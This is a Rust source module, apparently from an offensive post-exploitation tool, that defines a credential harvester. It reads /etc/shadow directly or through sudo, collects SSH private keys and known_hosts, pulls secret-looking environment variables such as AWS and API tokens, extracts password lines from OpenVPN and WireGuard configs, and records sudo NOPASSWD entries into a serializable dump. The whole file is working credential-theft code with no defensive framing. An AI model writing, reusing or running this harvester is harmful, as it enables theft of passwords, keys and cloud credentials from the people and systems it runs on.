//! Credential Dump - shadow, SSH keys, browser creds, keyring
//!
//! Extracts credentials from various sources.

use std::process::Command;
use std::fs;
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CredentialDump {
    pub timestamp: u64,
    pub hostname: String,
    pub source: String,
    pub credentials: Vec<Credential>,
    pub total_creds: usize,
    pub success: bool,
    pub output: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Credential {
    pub cred_type: String,
    pub username: Option<String>,
    pub hash: Option<String>,
    pub plaintext: Option<String>,
    pub file_path: Option<String>,
    pub note: String,
}

pub struct CredentialHarvester;

impl CredentialHarvester {
    pub fn new() -> Self { Self }
    
    /// Harvest all credential types
    pub fn harvest_all(&self) -> CredentialDump {
        log::info!("[CredDump] Starting credential harvest...");
        
        let hostname = hostname::get().map(|h| h.to_string_lossy().into_owned()).unwrap_or_default();
        let mut all_creds = Vec::new();
        let mut outputs = Vec::new();
        
        // 1. Shadow file
        if let Some((creds, msg)) = self.dump_shadow() {
            all_creds.extend(creds);
            outputs.push(msg);
        }
        
        // 2. SSH keys
        if let Some((creds, msg)) = self.dump_ssh_keys() {
            all_creds.extend(creds);
            outputs.push(msg);
        }
        
        // 3. Environment variables
        if let Some((creds, msg)) = self.dump_env_creds() {
            all_creds.extend(creds);
            outputs.push(msg);
        }
        
        // 4. Network configs
        if let Some((creds, msg)) = self.dump_network_creds() {
            all_creds.extend(creds);
            outputs.push(msg);
        }
        
        // 5. Sudo cache
        if let Some((creds, msg)) = self.dump_sudo_cache() {
            all_creds.extend(creds);
            outputs.push(msg);
        }
        
        let total = all_creds.len();
        CredentialDump {
            timestamp: std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_secs(),
            hostname,
            source: "ztl_credential_harvester".into(),
            total_creds: total,
            success: !all_creds.is_empty(),
            credentials: all_creds,
            output: outputs.join("\n"),
        }
    }
    
    fn dump_shadow(&self) -> Option<(Vec<Credential>, String)> {
        let mut creds = Vec::new();
        
        // Try direct read
        if let Ok(content) = fs::read_to_string("/etc/shadow") {
            for line in content.lines() {
                if let Some((user, hash)) = line.split_once(':') {
                    if !hash.contains('*') && !hash.contains('!') && !hash.is_empty() {
                        creds.push(Credential {
                            cred_type: "shadow_hash".into(),
                            username: Some(user.into()),
                            hash: Some(hash.into()),
                            plaintext: None,
                            file_path: Some("/etc/shadow".into()),
                            note: format!("Hash type: {}", Self::identify_hash_type(hash)),
                        });
                    }
                }
            }
            let count = creds.len();
            return Some((creds, format!("Shadow file: {} hashes", count)));
        }
        
        // Try sudo
        let output = Command::new("sudo").args(&["cat", "/etc/shadow"]).output().ok()?;
        if output.status.success() {
            let content = String::from_utf8_lossy(&output.stdout);
            for line in content.lines() {
                if let Some((user, hash)) = line.split_once(':') {
                    if !hash.contains('*') && !hash.contains('!') && !hash.is_empty() {
                        creds.push(Credential {
                            cred_type: "shadow_hash".into(),
                            username: Some(user.into()),
                            hash: Some(hash.into()),
                            plaintext: None,
                            file_path: Some("/etc/shadow".into()),
                            note: format!("Hash type: {}", Self::identify_hash_type(hash)),
                        });
                    }
                }
            }
            let count = creds.len();
            return Some((creds, format!("Shadow (sudo): {} hashes", count)));
        }
        
        None
    }
    
    fn dump_ssh_keys(&self) -> Option<(Vec<Credential>, String)> {
        let mut creds = Vec::new();
        let home = std::env::var("HOME").ok()?;
        
        let ssh_dir = format!("{}/.ssh", home);
        if !fs::exists(&ssh_dir).ok()? { return None; }
        
        let key_files = ["id_rsa", "id_ed25519", "id_ecdsa", "id_dsa"];
        for key in &key_files {
            let key_path = format!("{}/{}", ssh_dir, key);
            if let Ok(content) = fs::read_to_string(&key_path) {
                if content.contains("PRIVATE KEY") {
                    creds.push(Credential {
                        cred_type: "ssh_private_key".into(),
                        username: None,
                        hash: None,
                        plaintext: Some(content),
                        file_path: Some(key_path),
                        note: "SSH private key".into(),
                    });
                }
            }
        }
        
        // Known hosts
        let known_hosts = format!("{}/known_hosts", ssh_dir);
        if let Ok(content) = fs::read_to_string(&known_hosts) {
            let hosts: Vec<String> = content.lines()
                .filter_map(|l| l.split_whitespace().next().map(|h| h.split(',').next().unwrap_or(h).into()))
                .collect();
            if !hosts.is_empty() {
                creds.push(Credential {
                    cred_type: "ssh_known_hosts".into(),
                    username: None,
                    hash: None,
                    plaintext: Some(hosts.join("\n")),
                    file_path: Some(known_hosts),
                    note: format!("{} known hosts", hosts.len()),
                });
            }
        }
        
        let count = creds.len();
        if creds.is_empty() { None } else { Some((creds, format!("SSH: {} creds", count))) }
    }
    
    fn dump_env_creds(&self) -> Option<(Vec<Credential>, String)> {
        let mut creds = Vec::new();
        
        let secret_patterns = ["password", "secret", "key", "token", "api", "auth", "aws", "gcp", "azure"];
        
        for (key, value) in std::env::vars() {
            let key_lower = key.to_lowercase();
            if secret_patterns.iter().any(|p| key_lower.contains(p)) && !value.is_empty() && value.len() > 3 {
                creds.push(Credential {
                    cred_type: "environment_variable".into(),
                    username: None,
                    hash: None,
                    plaintext: Some(format!("{}={}", key, value)),
                    file_path: None,
                    note: format!("Env: {}", key),
                });
            }
        }
        
        let count = creds.len();
        if creds.is_empty() { None } else { Some((creds, format!("Environment: {} secrets", count))) }
    }
    
    fn dump_network_creds(&self) -> Option<(Vec<Credential>, String)> {
        let mut creds = Vec::new();
        
        // VPN configs
        let vpn_dirs = ["/etc/openvpn", "/etc/wireguard"];
        for dir in &vpn_dirs {
            if let Ok(entries) = fs::read_dir(dir) {
                for entry in entries.flatten() {
                    if let Ok(content) = fs::read_to_string(entry.path()) {
                        for line in content.lines() {
                            if line.contains("auth-user-pass") || line.contains("password") {
                                creds.push(Credential {
                                    cred_type: "vpn_credential".into(),
                                    username: None,
                                    hash: None,
                                    plaintext: Some(line.into()),
                                    file_path: Some(entry.path().to_string_lossy().into_owned()),
                                    note: "VPN credential".into(),
                                });
                            }
                        }
                    }
                }
            }
        }
        
        let count = creds.len();
        if creds.is_empty() { None } else { Some((creds, format!("Network: {} creds", count))) }
    }
    
    fn dump_sudo_cache(&self) -> Option<(Vec<Credential>, String)> {
        let mut creds = Vec::new();
        
        let output = Command::new("sudo").args(&["-l"]).output().ok()?;
        if output.status.success() {
            let content = String::from_utf8_lossy(&output.stdout);
            if content.contains("NOPASSWD") {
                creds.push(Credential {
                    cred_type: "sudo_nopasswd".into(),
                    username: None,
                    hash: None,
                    plaintext: Some(content.into_owned()),
                    file_path: Some("/etc/sudoers".into()),
                    note: "Sudo NOPASSWD entries".into(),
                });
            }
        }
        
        let count = creds.len();
        if creds.is_empty() { None } else { Some((creds, format!("Sudo: {} entries", count))) }
    }
    
    fn identify_hash_type(hash: &str) -> &str {
        if hash.starts_with("$1$") { return "MD5" }
        if hash.starts_with("$2") { return "Blowfish" }
        if hash.starts_with("$5$") { return "SHA-256" }
        if hash.starts_with("$6$") { return "SHA-512" }
        if hash.starts_with("$y$") { return "Yescrypt" }
        "Unknown"
    }
}

impl Default for CredentialHarvester {
    fn default() -> Self { Self::new() }
}